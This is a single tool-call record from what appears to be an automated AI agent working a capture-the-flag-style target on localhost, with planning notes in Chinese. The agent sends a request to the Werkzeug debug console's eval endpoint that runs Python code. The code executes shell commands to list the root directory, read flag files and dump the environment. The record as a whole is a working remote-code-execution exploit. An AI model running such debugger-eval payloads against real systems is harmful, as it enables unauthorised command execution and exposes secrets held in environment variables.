# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 调试台eval应对错误原始路径/login发，而非/console；重试frame eval

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 成功返回JSON result；若403则SECRET错、404则改触发新500重取frame","directly_call_identifier":"werkzeug_eval_on_login_frame","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":1,"delay-seconds":0,"https":"auto","max-body-size":8192,"method":"GET","packet":"POST {{PATH}} HTTP/1.1\nHost: 127.0.0.1:5003\nContent-Type: text/plain\nContent-Length: 68\nConnection: close\n\n__import__('os').popen('ls / \u0026\u0026 cat /flag* 2\u003e/dev/null; env').read()\n","paths":"/login?__debugger__=yes\u0026cmd=eval\u0026frm=140194265080880\u0026s=H51dIIzgA8ugGHJjRuLX","redirect-times":0,"timeout":10},"human_readable_thought":"调试台eval应对错误原始路径/login发，而非/console；重试frame eval","identifier":"werkzeug_console_exploit","next_movements":[{"content":"对/login原始路径发调试台eval；失败则触发新500重取frame id","id":"refresh_debug_frame","op":"doing"}]}
```

